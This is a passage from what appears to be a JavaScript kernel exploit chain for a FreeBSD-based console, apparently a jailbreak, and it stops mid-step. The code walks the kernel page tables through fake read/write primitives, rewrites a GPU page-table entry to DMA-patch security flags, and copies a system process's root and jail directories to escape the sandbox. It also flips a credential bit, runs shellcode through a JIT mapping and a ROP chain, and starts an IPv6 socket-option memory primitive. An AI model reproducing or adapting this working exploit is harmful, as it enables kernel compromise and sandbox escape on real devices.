          rq(stage + 0x11000 + 0x310); var cr3Lo = R_LO, cr3Hi = R_HI;
          sub64p(pml4Lo, pml4Hi, cr3Lo, cr3Hi); dmLo = BLO; dmHi = BHI;
          sub64p(opsLo, opsHi, 0x8277f7d0, 0xffffffff); slideLo = BLO; slideHi = BHI;
          add64p(0x81c94064, 0xffffffff, slideLo, slideHi); secLo = BLO; secHi = BHI;
          idx4 = (secHi >>> 7) & 0x1ff;
          idx3 = (((secHi << 2) | (secLo >>> 30)) & 0x1ff) >>> 0;
          idx2 = (secLo >>> 21) & 0x1ff;
          idx1 = (secLo >>> 12) & 0x1ff;
          sb('KRECON_DQ115_KSLIDE', 'ops=' + h32(opsHi) + ':' + h32(opsLo) + '|slide=' + h32(slideHi) + ':' + h32(slideLo) + '|pml4=' + h32(pml4Hi) + ':' + h32(pml4Lo) + '|cr3=' + h32(cr3Hi) + ':' + h32(cr3Lo) + '|dmap=' + h32(dmHi) + ':' + h32(dmLo) + '|sec=' + h32(secHi) + ':' + h32(secLo) + '|idx=' + idx4 + ',' + idx3 + ',' + idx2 + ',' + idx1);
          st = 104;
          break;
        case 104:
          add64(pml4Lo, pml4Hi, idx4 * 8);
          qFakeRead(ALO, AHI, 8, 0x10000);
          st = 105;
          break;
        case 105:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_PTFAIL', 'e4'); st = 72; break; }
          rq(stage + 0x10000); var e4Lo = R_LO, e4Hi = R_HI;
          var pa3Lo = (e4Lo & 0xfffff000) >>> 0, pa3Hi = e4Hi & 0x000fffff;
          sb('KRECON_DQ115_PT_E4', 'e4=' + h32(e4Hi) + ':' + h32(e4Lo) + '|pa=' + h32(pa3Hi) + ':' + h32(pa3Lo));
          add64p(dmLo, dmHi, pa3Lo, pa3Hi);
          add64(BLO, BHI, idx3 * 8);
          qFakeRead(ALO, AHI, 8, 0x10000);
          st = 106;
          break;
        case 106:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_PTFAIL', 'e3'); st = 72; break; }
          rq(stage + 0x10000); var e3Lo = R_LO, e3Hi = R_HI;
          var pa2Lo = (e3Lo & 0xfffff000) >>> 0, pa2Hi = e3Hi & 0x000fffff;
          sb('KRECON_DQ115_PT_E3', 'e3=' + h32(e3Hi) + ':' + h32(e3Lo) + '|pa=' + h32(pa2Hi) + ':' + h32(pa2Lo));
          add64p(dmLo, dmHi, pa2Lo, pa2Hi);
          add64(BLO, BHI, idx2 * 8);
          qFakeRead(ALO, AHI, 8, 0x10000);
          st = 107;
          break;
        case 107:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_PTFAIL', 'e2'); st = 72; break; }
          rq(stage + 0x10000); e2Lo = R_LO; e2Hi = R_HI;
          ps2m = (e2Lo & 0x80) !== 0 ? 1 : 0;
          var pa1Lo, pa1Hi;
          if (ps2m) { pa1Lo = (e2Lo & 0xffe00000) >>> 0; pa1Hi = e2Hi & 0x000fffff; }
          else { pa1Lo = (e2Lo & 0xfffff000) >>> 0; pa1Hi = e2Hi & 0x000fffff; }
          sb('KRECON_DQ115_PT_E2', 'e2=' + h32(e2Hi) + ':' + h32(e2Lo) + '|ps2m=' + ps2m + '|pa=' + h32(pa1Hi) + ':' + h32(pa1Lo));
          add64p(dmLo, dmHi, pa1Lo, pa1Hi);
          add64(BLO, BHI, idx1 * 8);
          qFakeRead(ALO, AHI, 8, 0x10000);
          st = 108;
          break;
        case 108:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_PTFAIL', 'e1'); st = 72; break; }
          rq(stage + 0x10000); e1Lo = R_LO; e1Hi = R_HI;
          if (ps2m) {
            physLo = (((e2Lo & 0xffe00000) | (secLo & 0x1fffff)) >>> 0);
            physHi = e2Hi & 0x000fffff;
          } else {
            physLo = (((e1Lo & 0xfffff000) | (secLo & 0xfff)) >>> 0);
            physHi = e1Hi & 0x000fffff;
          }
          sb('KRECON_DQ115_LEAF', 'e1=' + h32(e1Hi) + ':' + h32(e1Lo) + '|phys=' + h32(physHi) + ':' + h32(physLo));
          secPageGpuOff = bufVa - stage;
          var sfPageLo = (secLo & 0xfffff000) >>> 0;
          qFakeRead(sfPageLo, secHi, 0x1000, secPageGpuOff);
          st = 109;
          break;
        case 109:
          if (numAt(3) !== 0x1000) { sb('KRECON_DQ115_PGRDFAIL', 'rd=' + pstr(3)); st = 72; break; }
          rq(stage + secPageGpuOff); sfF0Lo = R_LO; sfF0Hi = R_HI;
          rq(stage + secPageGpuOff + 0x64); sfFlagsLo = R_LO; sfFlagsHi = R_HI;
          var physPgLo = (physLo & 0xfffff000) >>> 0;
          add64p(dmLo, dmHi, physPgLo, physHi);
          add64(BLO, BHI, 0);
          qFakeRead(ALO, AHI, 0x100, 0x11000);
          st = 1091;
          break;
        case 1091:
          if (numAt(3) !== 0x100) { sb('KRECON_DQ115_PHYSCHK', 'rd=' + pstr(3) + '|ok=0'); st = 72; break; }
          rq(stage + 0x11000); var pqLo = R_LO, pqHi = R_HI;
          rq(stage + 0x11000 + 0x64); var pvLo = R_LO, pvHi = R_HI;
          var physOk = (pvLo === sfFlagsLo && pvHi === sfFlagsHi && pqLo === sfF0Lo && pqHi === sfF0Hi) ? 1 : 0;
          sb('KRECON_DQ115_PHYSCHK', 'ok=' + physOk + '|f=' + h32(pvHi) + ':' + h32(pvLo) + '|q0=' + h32(pqHi) + ':' + h32(pqLo));
          if (!physOk) { st = 72; break; }
          var pg = stage + secPageGpuOff + 0x64;
          w32(pg, (sfFlagsLo | 0x14) >>> 0); w32(pg + 4, sfFlagsHi);
          rq(pg + 8); var tLo2 = R_LO, tHi2 = R_HI;
          w32(pg + 8, ((tLo2 & 0xffff00ff) | 0x8200) >>> 0); w32(pg + 12, tHi2);
          w32(pg + 0x24, 0x00010300); w32(pg + 0x28, 0);
          w32(pg + 0x88, 0); w32(pg + 0x8c, 1);
          sb('KRECON_DQ115_PG', 'flags=' + h32(sfFlagsHi) + ':' + h32(sfFlagsLo) + '|target=' + h32(tHi2) + ':' + h32(tLo2));
          req(477, 0x640000000, 0x4000, 0x33, 0x11, shmFd, 0);
          st = 110;
          break;
        case 110:
          sb('KRECON_DQ115_COPYMMAP', 'res=' + pstr(0));
          add64p(0x83dea570, 0xffffffff, slideLo, slideHi);
          add64(BLO, BHI, 0x600);
          gvmLo = ALO; gvmHi = AHI;
          add64(gvmLo, gvmHi, 0x38);
          qFakeRead(ALO, AHI, 8, 0x10000);
          st = 111;
          break;
        case 111:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_GVMFAIL', 'rd=' + pstr(3)); st = 72; break; }
          rq(stage + 0x10000); gvmQ38Lo = R_LO; gvmQ38Hi = R_HI;
          copyVa = 0x640002000;
          idx39 = Math.floor(copyVa / 549755813888) & 0x1ff;
          idx30 = Math.floor(copyVa / 1073741824) & 0x1ff;
          idx21 = Math.floor(copyVa / 2097152) & 0x1ff;
          idx8k = Math.floor(copyVa / 8192) & 0xff;
          idx64k = Math.floor(copyVa / 65536) & 0x1f;
          sb('KRECON_DQ115_GVM', 'gvm=' + h32(gvmHi) + ':' + h32(gvmLo) + '|q38=' + h32(gvmQ38Hi) + ':' + h32(gvmQ38Lo) + '|idx=' + idx39 + ',' + idx30 + ',' + idx21 + ',' + idx64k + ',' + idx8k);
          add64(gvmQ38Lo, gvmQ38Hi, idx39 * 8);
          qFakeRead(ALO, AHI, 8, 0x10000);
          st = 112;
          break;
        case 112:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_GPUFAIL', 'e39'); st = 72; break; }
          rq(stage + 0x10000); var e39Lo = R_LO, e39Hi = R_HI;
          p30Lo = (e39Lo & 0xffffffc0) >>> 0; p30Hi = e39Hi & 0x0000ffff;
          sb('KRECON_DQ115_GPU_E39', 'e39=' + h32(e39Hi) + ':' + h32(e39Lo) + '|p30=' + h32(p30Hi) + ':' + h32(p30Lo));
          add64p(dmLo, dmHi, p30Lo, p30Hi);
          add64(BLO, BHI, idx30 * 8);
          qFakeRead(ALO, AHI, 8, 0x10000);
          st = 113;
          break;
        case 113:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_GPUFAIL', 'e30'); st = 72; break; }
          rq(stage + 0x10000); var e30Lo = R_LO, e30Hi = R_HI;
          var p21Lo = (e30Lo & 0xffffffc0) >>> 0, p21Hi = e30Hi & 0x0000ffff;
          sb('KRECON_DQ115_GPU_E30', 'e30=' + h32(e30Hi) + ':' + h32(e30Lo) + '|p21=' + h32(p21Hi) + ':' + h32(p21Lo));
          add64p(dmLo, dmHi, p21Lo, p21Hi);
          add64(BLO, BHI, idx21 * 8);
          qFakeRead(ALO, AHI, 8, 0x10000);
          st = 114;
          break;
        case 114:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_GPUFAIL', 'e21'); st = 72; break; }
          rq(stage + 0x10000); var e21Lo = R_LO, e21Hi = R_HI;
          var ltLo = (e21Lo & 0xffffffc0) >>> 0, ltHi = e21Hi & 0x0000ffff;
          add64p(dmLo, dmHi, ltLo, ltHi); leafTblVaLo = BLO; leafTblVaHi = BHI;
          sb('KRECON_DQ115_GPU_E21', 'e21=' + h32(e21Hi) + ':' + h32(e21Lo) + '|lt=' + h32(ltHi) + ':' + h32(ltLo) + '|ltVa=' + h32(leafTblVaHi) + ':' + h32(leafTblVaLo));
          qFakeRead(leafTblVaLo, leafTblVaHi, 0x1000, 0x10000);
          st = 115;
          break;
        case 115:
          if (numAt(3) !== 0x1000) { sb('KRECON_DQ115_GPUFAIL', 'ltab'); st = 72; break; }
          var off64 = idx64k * 8, off8k = 0x800 + idx8k * 8;
          rq(stage + 0x10000 + off64); leaf64Lo = R_LO; leaf64Hi = R_HI;
          rq(stage + 0x10000 + off8k); leaf8kLo = R_LO; leaf8kHi = R_HI;
          add64(leafTblVaLo, leafTblVaHi, off8k); leafAddrLo = ALO; leafAddrHi = AHI;
          newLeafLo = ((leaf8kLo & 0x00000fff) | (physLo & 0xfffff000)) >>> 0;
          newLeafHi = ((leaf8kHi & 0xfffffff0) | (physHi & 0x0000000f)) >>> 0;
          oldLeafLo = leaf8kLo; oldLeafHi = leaf8kHi;
          sb('KRECON_DQ115_GPULEAF', 'leaf64=' + h32(leaf64Hi) + ':' + h32(leaf64Lo) + '|leaf8k=' + h32(leaf8kHi) + ':' + h32(leaf8kLo) + '|loc=' + h32(leafAddrHi) + ':' + h32(leafAddrLo) + '|new=' + h32(newLeafHi) + ':' + h32(newLeafLo));
          w32(stage + 0x10500, newLeafLo); w32(stage + 0x10504, newLeafHi);
          qFakeWrite(leafAddrLo, leafAddrHi, 8, 0x10500);
          st = 116;
          break;
        case 116:
          sb('KRECON_DQ115_LEAFWR', 'wr=' + pstr(3) + '|dr=' + pstr(4) + '|pay=' + pstr(0));
          qFakeRead(leafAddrLo, leafAddrHi, 8, 0x10000);
          st = 1161;
          break;
        case 1161:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_LEAFCHK', 'rd=' + pstr(3) + '|ok=0'); st = 72; break; }
          rq(stage + 0x10000);
          var lkOk = (R_LO === newLeafLo && R_HI === newLeafHi) ? 1 : 0;
          sb('KRECON_DQ115_LEAFCHK', 'ok=' + lkOk + '|v=' + h32(R_HI) + ':' + h32(R_LO) + '|want=' + h32(newLeafHi) + ':' + h32(newLeafLo));
          if (!lkOk) { st = 72; break; }
          w32(stage + secPageGpuOff, sfF0Lo); w32(stage + secPageGpuOff + 4, sfF0Hi);
          setCmd(stage + secPageGpuOff, 0x640002000, 0x1000);
          req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
          w32(tsVa, 1); w32(tsVa + 4, 0); w32(tsVa + 8, 0); w32(tsVa + 0xC, 0);
          req(240, tsVa, 0, 0, 0, 0, 0);
          st = 117;
          break;
        case 117:
          var nsRv = numAt(1);
          sb('KRECON_DQ115_DMA', 'io=' + pstr(0) + '|ns=' + pstr(1));
          var spEnd = Date.now() + 200; while (Date.now() < spEnd) {}
          w32(tsVa, 0); w32(tsVa + 4, 0); w32(tsVa + 8, 100000000); w32(tsVa + 0xC, 0);
          w32(stage + 0x10508, oldLeafLo); w32(stage + 0x1050C, oldLeafHi);
          qFakeWrite(leafAddrLo, leafAddrHi, 8, 0x10508);
          st = 118;
          break;
        case 118:
          sb('KRECON_DQ115_LEAFREST', 'wr=' + pstr(3) + '|dr=' + pstr(4));
          qFakeRead((secLo & 0xfffff000) >>> 0, secHi, 0x100, 0x11000);
          st = 119;
          break;
        case 119:
          if (numAt(3) !== 0x100) { sb('KRECON_DQ115_SFRD', 'rd=' + pstr(3)); st = 72; break; }
          rq(stage + 0x11000 + 0x64);
          var sfNowLo = R_LO, sfNowHi = R_HI;
          var sfOk = (sfNowLo === ((sfFlagsLo | 0x14) >>> 0) && sfNowHi === sfFlagsHi) ? 1 : 0;
          sb('KRECON_DQ115_SECFLAGS', 'rd=' + pstr(3) + '|flags=' + h32(sfNowHi) + ':' + h32(sfNowLo) + '|want=' + h32(sfFlagsHi) + ':' + h32((sfFlagsLo | 0x14) >>> 0) + '|ok=' + sfOk);
          qFakeRead(leafAddrLo, leafAddrHi, 8, 0x10000);
          st = 120;
          break;
        case 120:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_LEAFRD', 'rd=' + pstr(3)); st = 72; break; }
          rq(stage + 0x10000);
          var restOk = (R_LO === oldLeafLo && R_HI === oldLeafHi) ? 1 : 0;
          sb('KRECON_DQ115_VERIFY', 'leafRestored=' + restOk + '|leaf=' + h32(R_HI) + ':' + h32(R_LO));
          st = 130;
          break;
        case 130:
          add64(procLo, procHi, 0x40);
          qFakeRead(ALO, AHI, 0x20, 0x2000);
          st = 131;
          break;
        case 131:
          if (numAt(3) !== 0x20) { sb('KRECON_DQ115_ESCFAIL', 'proc'); st = 72; break; }
          rq(stage + 0x2008);
          escOurFdLo = R_LO; escOurFdHi = R_HI;
          sb('KRECON_DQ115_ESC_OUR', 'fd=' + h32(escOurFdHi) + ':' + h32(escOurFdLo));
          if (escOurFdHi < 0xffff8000) { sb('KRECON_DQ115_ESCFAIL', 'ourfd'); st = 72; break; }
          qFakeRead(escOurFdLo, escOurFdHi, 0x20, 0x2000);
          st = 132;
          break;
        case 132:
          if (numAt(3) !== 0x20) { sb('KRECON_DQ115_ESCFAIL', 'ourfdr'); st = 72; break; }
          rq(stage + 0x2008); escCdirLo = R_LO; escCdirHi = R_HI;
          rq(stage + 0x2010); escRdirLo = R_LO; escRdirHi = R_HI;
          rq(stage + 0x2018); escJdirLo = R_LO; escJdirHi = R_HI;
          sb('KRECON_DQ115_ESC_DIRS', 'cdir=' + h32(escCdirHi) + ':' + h32(escCdirLo) + '|rdir=' + h32(escRdirHi) + ':' + h32(escRdirLo) + '|jdir=' + h32(escJdirHi) + ':' + h32(escJdirLo));
          add64p(secLo, secHi, 0x1b35e3c, 0);
          escAllprocLo = BLO; escAllprocHi = BHI;
          qFakeRead(escAllprocLo, escAllprocHi, 8, 0x2000);
          st = 133;
          break;
        case 133:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_ESCFAIL', 'allproc'); st = 72; break; }
          rq(stage + 0x2000); escProcLo = R_LO; escProcHi = R_HI;
          sb('KRECON_DQ115_ESC_AP', 'allproc=' + h32(escAllprocHi) + ':' + h32(escAllprocLo) + '|first=' + h32(escProcHi) + ':' + h32(escProcLo));
          if (escProcHi < 0xffff8000) { sb('KRECON_DQ115_ESCFAIL', 'first'); st = 72; break; }
          escCnt = 0;
          st = 134;
          break;
        case 134:
          if (escCnt >= 80) { sb('KRECON_DQ115_ESCFAIL', 'noproc'); st = 72; break; }
          qFakeRead(escProcLo, escProcHi, 0x600, 0x2000);
          st = 135;
          break;
        case 135:
          if (numAt(3) !== 0x600) { sb('KRECON_DQ115_ESCFAIL', 'procread'); st = 72; break; }
          rq(stage + 0x2000); escNextLo = R_LO; escNextHi = R_HI;
          rq(stage + 0x2000 + 0x5e4); var c0lo = R_LO, c0hi = R_HI;
          rq(stage + 0x2000 + 0x5ec); var c1lo = R_LO;
          if (c0lo === 0x53656353 && c0hi === 0x6c6c6568 && (c1lo & 0xffff) === 0x4955) {
            escShProcLo = escProcLo; escShProcHi = escProcHi;
            sb('KRECON_DQ115_ESC_PROC', 'found=1|cnt=' + escCnt + '|proc=' + h32(escShProcHi) + ':' + h32(escShProcLo) + '|next=' + h32(escNextHi) + ':' + h32(escNextLo));
            st = 136;
          } else {
            escCnt++;
            escProcLo = escNextLo; escProcHi = escNextHi;
            if (escProcHi < 0xffff8000) { sb('KRECON_DQ115_ESCFAIL', 'listend|cnt=' + escCnt); st = 72; break; }
            st = 134;
          }
          break;
        case 136:
          add64(escShProcLo, escShProcHi, 0x40);
          qFakeRead(ALO, AHI, 0x20, 0x2000);
          st = 137;
          break;
        case 137:
          if (numAt(3) !== 0x20) { sb('KRECON_DQ115_ESCFAIL', 'shproc'); st = 72; break; }
          rq(stage + 0x2008); escShFdLo = R_LO; escShFdHi = R_HI;
          sb('KRECON_DQ115_ESC_SHF', 'fd=' + h32(escShFdHi) + ':' + h32(escShFdLo));
          if (escShFdHi < 0xffff8000) { sb('KRECON_DQ115_ESCFAIL', 'shfd'); st = 72; break; }
          qFakeRead(escShFdLo, escShFdHi, 0x20, 0x2000);
          st = 138;
          break;
        case 138:
          if (numAt(3) !== 0x20) { sb('KRECON_DQ115_ESCFAIL', 'shfdr'); st = 72; break; }
          rq(stage + 0x2008); escShCdirLo = R_LO; escShCdirHi = R_HI;
          rq(stage + 0x2010); escShRdirLo = R_LO; escShRdirHi = R_HI;
          rq(stage + 0x2018); escShJdirLo = R_LO; escShJdirHi = R_HI;
          sb('KRECON_DQ115_ESC_SHDIR', 'cdir=' + h32(escShCdirHi) + ':' + h32(escShCdirLo) + '|rdir=' + h32(escShRdirHi) + ':' + h32(escShRdirLo) + '|jdir=' + h32(escShJdirHi) + ':' + h32(escShJdirLo));
          add64(escAllprocLo, escAllprocHi, 0x881670);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 139;
          break;
        case 139:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_ESCFAIL', 'rootvar'); st = 72; break; }
          rq(stage + 0x2000); escRootLo = R_LO; escRootHi = R_HI;
          sb('KRECON_DQ115_ESC_ROOT', 'root=' + h32(escRootHi) + ':' + h32(escRootLo));
          if (escRootHi < 0xffff8000) { sb('KRECON_DQ115_ESCFAIL', 'root'); st = 72; break; }
          add64(procLo, procHi, 0x3e8);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 140;
          break;
        case 140:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_ESCFAIL', 'dyn'); st = 72; break; }
          rq(stage + 0x2000); escDynLo = R_LO; escDynHi = R_HI;
          sb('KRECON_DQ115_ESC_DYN', 'dyn=' + h32(escDynHi) + ':' + h32(escDynLo));
          if (escDynHi < 0xffff8000) { sb('KRECON_DQ115_ESCFAIL', 'dynd'); st = 72; break; }
          add64(escDynLo, escDynHi, 0xf0);
          qFakeRead(ALO, AHI, 0x10, 0x2000);
          st = 141;
          break;
        case 141:
          if (numAt(3) !== 0x10) { sb('KRECON_DQ115_ESCFAIL', 'dynold'); st = 72; break; }
          rq(stage + 0x2000); escDynO0Lo = R_LO; escDynO0Hi = R_HI;
          rq(stage + 0x2008); escDynO1Lo = R_LO; escDynO1Hi = R_HI;
          w32(stage + 0x3100, 0); w32(stage + 0x3104, 0);
          w32(stage + 0x3108, 0xffffffff); w32(stage + 0x310c, 0xffffffff);
          add64(escDynLo, escDynHi, 0xf0);
          qFakeWrite(ALO, AHI, 0x10, 0x3100);
          st = 142;
          break;
        case 142:
          sb('KRECON_DQ115_ESC_WRDYN', 'wr=' + pstr(3) + '|old=' + h32(escDynO0Hi) + ':' + h32(escDynO0Lo) + ',' + h32(escDynO1Hi) + ':' + h32(escDynO1Lo));
          if (numAt(3) !== 0x10) { sb('KRECON_DQ115_ESCFAIL', 'wrdyn'); st = 145; break; }
          w32(stage + 0x3120, escRootLo); w32(stage + 0x3124, escRootHi);
          w32(stage + 0x3128, escRootLo); w32(stage + 0x312c, escRootHi);
          w32(stage + 0x3130, escRootLo); w32(stage + 0x3134, escRootHi);
          add64(escOurFdLo, escOurFdHi, 8);
          qFakeWrite(ALO, AHI, 0x18, 0x3120);
          st = 143;
          break;
        case 143:
          sb('KRECON_DQ115_ESC_WRDIR', 'wr=' + pstr(3));
          if (numAt(3) !== 0x18) { sb('KRECON_DQ115_ESCFAIL', 'wrdir'); st = 145; break; }
          w32(stage + 0x3000, 0x7379732f);
          w32(stage + 0x3004, 0x006d6574);
          req(24, 0, 0, 0, 0, 0, 0);
          req(585, 0, 0, 0, 0, 0, 0);
          req(5, stage + 0x3000, 0, 0, 0, 0, 0);
          st = 144;
          break;
        case 144:
          var eu = numAt(0), eisb = numAt(1), efd = numAt(2);
          sb('KRECON_DQ115_ESC_VERIFY', 'uid=' + h32(eu) + '|isb=' + h32(eisb) + '|openFd=' + h32(efd));
          if (efd >= 0 && efd < 0x100000) { req(6, efd, 0, 0, 0, 0, 0); st = 145; } else st = 145;
          break;
        case 145:
          w32(stage + 0x3140, escCdirLo); w32(stage + 0x3144, escCdirHi);
          w32(stage + 0x3148, escRdirLo); w32(stage + 0x314c, escRdirHi);
          w32(stage + 0x3150, escJdirLo); w32(stage + 0x3154, escJdirHi);
          add64(escOurFdLo, escOurFdHi, 8);
          qFakeWrite(ALO, AHI, 0x18, 0x3140);
          st = 146;
          break;
        case 146:
          sb('KRECON_DQ115_ESC_RSTDIR', 'wr=' + pstr(3));
          w32(stage + 0x3160, escDynO0Lo); w32(stage + 0x3164, escDynO0Hi);
          w32(stage + 0x3168, escDynO1Lo); w32(stage + 0x316c, escDynO1Hi);
          add64(escDynLo, escDynHi, 0xf0);
          qFakeWrite(ALO, AHI, 0x10, 0x3160);
          st = 147;
          break;
        case 147:
          sb('KRECON_DQ115_ESC_RSTDYN', 'wr=' + pstr(3));
          st = 150;
          break;
        case 150:
          req(477, 0, 0x4000, 5, 1, jxCreateFd, 0);
          st = 151;
          break;
        case 151:
          jxRx = numAt(0);
          sb('KRECON_DQ115_JX_RX', 'rx=' + h32(hi32(jxRx)) + ':' + h32(lo32(jxRx)) + '|jxC=' + jxCreateFd);
          if (jxRx < 0x10000 || jxRx > 0x800000000000) { sb('KRECON_DQ115_FCALL', 'fail=rxmap'); st = 72; break; }
          req(477, 0, 0x4000, 3, 1, jxAliasFd, 0);
          st = 152;
          break;
        case 152:
          jxRw = numAt(0);
          sb('KRECON_DQ115_JX_RW', 'rw=' + h32(hi32(jxRw)) + ':' + h32(lo32(jxRw)) + '|jxA=' + jxAliasFd);
          if (jxRw < 0x10000 || jxRw > 0x800000000000) { sb('KRECON_DQ115_FCALL', 'fail=rwmap'); st = 72; break; }
          w32(jxRw, 0x7788b848);
          w32(jxRw + 4, 0x33445566);
          w32(jxRw + 8, 0x89481122);
          w32(jxRw + 12, 0x9090c307);
          rq(jxRw);
          sb('KRECON_DQ115_JX_SC', 'q0=' + h32(R_HI) + ':' + h32(R_LO));
          wq(stage + 0x8100, 0);
          wq(stage + 0x8108, 0);
          fcallStack = stage + 0x8008;
          wq(fcallStack, RAXG);
          wq(fcallStack + 8, 0);
          w32(fcallStack + 0x10, 0); w32(fcallStack + 0x14, 0xfffe0000);
          wq(fcallStack + 0x18, 0);
          wq(fcallStack + 0x20, POP_RSI);
          wq(fcallStack + 0x28, SCR - 0x9cf0);
          wq(fcallStack + 0x30, T);
          wq(fcallStack + 0x38, W4);
          sv13lo = lo32(jxRx); sv13hi = hi32(jxRx);
          sv15lo = lo32(fcallStack); sv15hi = hi32(fcallStack);
          sb('KRECON_DQ115_FCALL', 'entry=' + h32(hi32(jxRx)) + ':' + h32(lo32(jxRx)) + '|stk=' + h32(lo32(fcallStack)) + '|arg=' + h32(lo32(stage + 0x8100)) + '|T=' + h32(lo32(T)));
          req(0, stage + 0x8100, 0, 0, 0, 0, 0);
          st = 153;
          break;
        case 153:
          sv13lo = lo32(RAXG); sv13hi = hi32(RAXG);
          sv15lo = lo32(SSP); sv15hi = hi32(SSP);
          rq(stage + 0x8100);
          var fOk = (R_LO === 0x55667788 && R_HI === 0x11223344) ? 1 : 0;
          sb('KRECON_DQ115_JX_RET', 'out=' + h32(R_HI) + ':' + h32(R_LO) + '|ok=' + fOk + '|val=' + (R_HI * 4294967296 + R_LO));
          st = fOk ? 160 : 72;
          break;
        case 160:
          add64(fcredLo, fcredHi, 0x68);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 161;
          break;
        case 161:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'credrd'); st = 72; break; }
          rq(stage + 0x2000);
          q115CredLo = R_LO; q115CredHi = R_HI;
          var q115NewHi = (q115CredHi & 0xDFFFFFFF) >>> 0;
          sb('KRECON_DQ115_CREDBIT', 'q=' + h32(q115CredHi) + ':' + h32(q115CredLo) + '|b6f=' + h32((q115CredHi >>> 24) & 0xff) + '|newhi=' + h32(q115NewHi));
          w32(stage + 0x3180, q115CredLo); w32(stage + 0x3184, q115NewHi);
          add64(fcredLo, fcredHi, 0x68);
          qFakeWrite(ALO, AHI, 8, 0x3180);
          st = 162;
          break;
        case 162:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'credwr'); st = 72; break; }
          add64(fcredLo, fcredHi, 0x68);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 163;
          break;
        case 163:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'credchk'); st = 72; break; }
          rq(stage + 0x2000);
          var q115WantHi = (q115CredHi & 0xDFFFFFFF) >>> 0;
          var q115BitOk = (R_LO === q115CredLo && R_HI === q115WantHi) ? 1 : 0;
          sb('KRECON_DQ115_CREDCHK', 'ok=' + q115BitOk + '|now=' + h32(R_HI) + ':' + h32(R_LO));
          if (!q115BitOk) { st = 72; break; }
          req(687, stage + 0x1D500, 0, 0, 0, 0, 0);
          st = 164;
          break;
        case 164:
          var q115P2Rv = numAt(0);
          rq(stage + 0x1D500);
          q115Pipe0 = R_LO; q115Pipe1 = R_HI;
          sb('KRECON_DQ115_RWPIPE', 'rv=' + pstr(0) + '|pipe0=' + q115Pipe0 + '|pipe1=' + q115Pipe1);
          if (q115P2Rv !== 0 || q115Pipe0 <= 0 || q115Pipe1 <= 0 || q115Pipe0 === q115Pipe1) { sb('KRECON_DQ115_FAIL', 'pipe2'); st = 72; break; }
          add64(procLo, procHi, 0x48);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 165;
          break;
        case 165:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'pfd'); st = 72; break; }
          rq(stage + 0x2000); q115PfdLo = R_LO; q115PfdHi = R_HI;
          sb('KRECON_DQ115_PFD', 'pfd=' + h32(q115PfdHi) + ':' + h32(q115PfdLo));
          if (q115PfdHi < 0xffff8000) { st = 72; break; }
          qFakeRead(q115PfdLo, q115PfdHi, 8, 0x2000);
          st = 166;
          break;
        case 166:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'files'); st = 72; break; }
          rq(stage + 0x2000); q115FilesLo = R_LO; q115FilesHi = R_HI;
          sb('KRECON_DQ115_FILES', 'files=' + h32(q115FilesHi) + ':' + h32(q115FilesLo) + '|fd=' + q115Pipe0);
          if (q115FilesHi < 0xffff8000) { st = 72; break; }
          add64(q115FilesLo, q115FilesHi, 8 + 0x30 * q115Pipe0);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 167;
          break;
        case 167:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'pfile'); st = 72; break; }
          rq(stage + 0x2000); var q115FpLo = R_LO, q115FpHi = R_HI;
          sb('KRECON_DQ115_PFILE', 'file=' + h32(q115FpHi) + ':' + h32(q115FpLo));
          if (q115FpHi < 0xffff8000) { st = 72; break; }
          qFakeRead(q115FpLo, q115FpHi, 8, 0x2000);
          st = 168;
          break;
        case 168:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'kpipe'); st = 72; break; }
          rq(stage + 0x2000); q115KpipeLo = R_LO; q115KpipeHi = R_HI;
          sb('KRECON_DQ115_KPIPE', 'kpipe=' + h32(q115KpipeHi) + ':' + h32(q115KpipeLo));
          if (q115KpipeHi < 0xffff8000) { st = 72; break; }
          req(97, 28, 2, 17, 0, 0, 0);
          st = 169;
          break;
        case 169:
          q115MasterFd = numAt(0);
          sb('KRECON_DQ115_SOCKM', 'fd=' + pstr(0));
          if (q115MasterFd <= 0 || q115MasterFd > 0x100000) { sb('KRECON_DQ115_FAIL', 'sockm'); st = 72; break; }
          w32(stage + 0x1D100, 20); w32(stage + 0x1D104, 41); w32(stage + 0x1D108, 61);
          w32(stage + 0x1D10C, 0); w32(stage + 0x1D110, 0); w32(stage + 0x1D114, 0);
          req(105, q115MasterFd, 41, 25, stage + 0x1D100, 24, 0);
          st = 170;
          break;
        case 170:
          sb('KRECON_DQ115_SETM', 'rv=' + pstr(0));
          if (numAt(0) !== 0) { sb('KRECON_DQ115_FAIL', 'setm'); st = 72; break; }
          req(97, 28, 2, 17, 0, 0, 0);
          st = 171;
          break;
        case 171:
          q115VictimFd = numAt(0);
          sb('KRECON_DQ115_SOCKV', 'fd=' + pstr(0));
          if (q115VictimFd <= 0 || q115VictimFd > 0x100000 || q115VictimFd === q115MasterFd) { sb('KRECON_DQ115_FAIL', 'sockv'); st = 72; break; }
          w32(stage + 0x1D140, 0); w32(stage + 0x1D144, 0); w32(stage + 0x1D148, 0); w32(stage + 0x1D14C, 0); w32(stage + 0x1D150, 0);
          req(105, q115VictimFd, 41, 46, stage + 0x1D140, 20, 0);
          st = 172;
          break;
        case 172:
          sb('KRECON_DQ115_SETV', 'rv=' + pstr(0));
